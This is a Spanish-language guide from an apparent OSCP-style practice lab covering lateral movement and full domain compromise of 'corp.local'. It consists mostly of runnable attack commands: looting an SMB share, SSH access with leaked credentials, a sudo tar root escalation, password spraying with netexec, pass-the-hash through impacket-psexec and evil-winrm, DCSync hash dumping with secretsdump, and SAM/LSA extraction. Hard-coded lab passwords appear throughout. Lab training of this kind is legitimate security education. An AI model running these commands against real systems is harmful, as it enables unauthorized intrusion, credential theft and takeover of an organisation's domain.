# Guía 06 · Lateral Movement y Domain Admin

Tienes credenciales de varios usuarios del dominio, incluida **`svc_sql` (Domain Admin)**. Ahora: moverte lateralmente a `files01`, y demostrar control total del dominio.

> Antepón `proxychains4` (o usa ligolo) para los objetivos `172.16.50.x`.

---

## 1. Movimiento lateral a files01 (SMB → SSH)

### Loot del file server
`files01` (172.16.50.20) comparte `[backups]`, accesible con `svc_web`:
```bash
smbclient //172.16.50.20/backups -U 'svc_web%Webpass123!' -c 'ls'
smbclient //172.16.50.20/backups -U 'svc_web%Webpass123!' -c 'get README.txt; get onboarding-IT.txt'
cat README.txt            # 🏁 FLAG-FILES01
cat onboarding-IT.txt     # filtra credenciales SSH de mrossi:  mrossi / Autumn2023!
```

### Foothold por SSH
```bash
ssh mrossi@172.16.50.20            # password: Autumn2023!
id                                 # uid=1001(mrossi)
```

### PrivEsc en files01 → root
```bash
sudo -l
#   (root) NOPASSWD: /usr/bin/tar
```
`tar` como root → GTFOBins (`--checkpoint-action=exec`):
```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
# ahora eres root:
id ; cat /root/flag.txt            # 🏁 FLAG-FILES01-ROOT
```

---

## 2. Reutilización de credenciales (Pass-the-Password / Pass-the-Hash)

Con una credencial válida, **pruébala en todas las máquinas** (spraying de una cuenta contra hosts). netexec valida en bloque:
```bash
nxc smb 172.16.50.10 172.16.50.20 -u svc_sql -p letmein          # ¿(Pwn3d!) en algún host?
```
Si tuvieras un **hash NTLM** en vez de la contraseña, harías **Pass-the-Hash**:
```bash
nxc smb <IP> -u Administrator -H <NTLM_HASH>
impacket-psexec -hashes :<NTLM_HASH> Administrator@<IP>
```

---

## 3. Compromiso del dominio con `svc_sql` (Domain Admin)

`svc_sql` pertenece a **Domain Admins**. Eso te da control total del DC.

### Acceso al recurso restringido (prueba de DA)
El share `[it-admin]` del DC solo lo pueden leer los **Domain Admins**:
```bash
# con svc_web (usuario normal) -> DENEGADO:
smbclient //172.16.50.10/it-admin -U 'corp.local\svc_web%Webpass123!' -c 'ls'
#   -> NT_STATUS_ACCESS_DENIED

# con svc_sql (Domain Admin) -> ACCESO:
smbclient //172.16.50.10/it-admin -U 'corp.local\svc_sql%letmein' -c 'get da_secret.txt'
cat da_secret.txt          # 🏁 FLAG-DC01-DA
```

### DCSync / volcado del dominio (técnica del examen)
Un Domain Admin puede **replicar los secretos del DC** (todos los hashes, incluido `krbtgt` y `Administrator`) con **DCSync**:
```bash
impacket-secretsdump corp.local/svc_sql:letmein@172.16.50.10 -just-dc
impacket-secretsdump corp.local/svc_sql:letmein@172.16.50.10 -just-dc-user Administrator
```
Con el hash NTLM del `Administrator` del dominio harías **Pass-the-Hash** contra cualquier máquina:
```bash
impacket-psexec -hashes :<hash_administrator> Administrator@172.16.50.10
evil-winrm -i 172.16.50.10 -u Administrator -H <hash_administrator>
```
Y con el hash de **`krbtgt`** podrías forjar un **Golden Ticket** (persistencia total del dominio).

> ⚠️ **Nota del laboratorio:** el DCSync por DRSUAPI contra este DC **Samba** puede fallar por incompatibilidades de impacket con Samba (verás un error tipo *"byte indices must be integers"*). Los **comandos son los del examen real (Windows)** y debes dominarlos. En este lab, la **prueba de Domain Admin** es leer el recurso `[it-admin]` con `svc_sql` (arriba), que solo los DA pueden abrir → **FLAG-DC01-DA**.

---

## 4. Post-explotación de dominio (referencia OSCP)

Otras técnicas que el examen puede requerir:
```bash
# ejecución remota con credenciales/hash de admin:
impacket-psexec  corp.local/svc_sql:letmein@<IP>
impacket-wmiexec corp.local/svc_sql:letmein@<IP>
evil-winrm -i <IP> -u <user> -p <pass>            # si hay WinRM (5985)

# volcar SAM/LSA local de una máquina comprometida:
nxc smb <IP> -u <admin> -p <pass> --sam --lsa
```

---

## 🏁 Recuento de flags del dominio

| Flag | Cómo |
|------|------|
| FLAG-DC01-USER | share `[corp]` con cualquier credencial de dominio (svc_web) |
| FLAG-FILES01 | share `[backups]` de files01 (svc_web) |
| FLAG-FILES01-ROOT | SSH mrossi → `sudo tar` → root (bonus) |
| FLAG-DC01-DA | share `[it-admin]` solo con Domain Admin (svc_sql) |

¡Dominio comprometido! Repasa el [Cheatsheet](08-cheatsheet.md) o pasa al Track B: [Buffer Overflow](07-buffer-overflow.md).
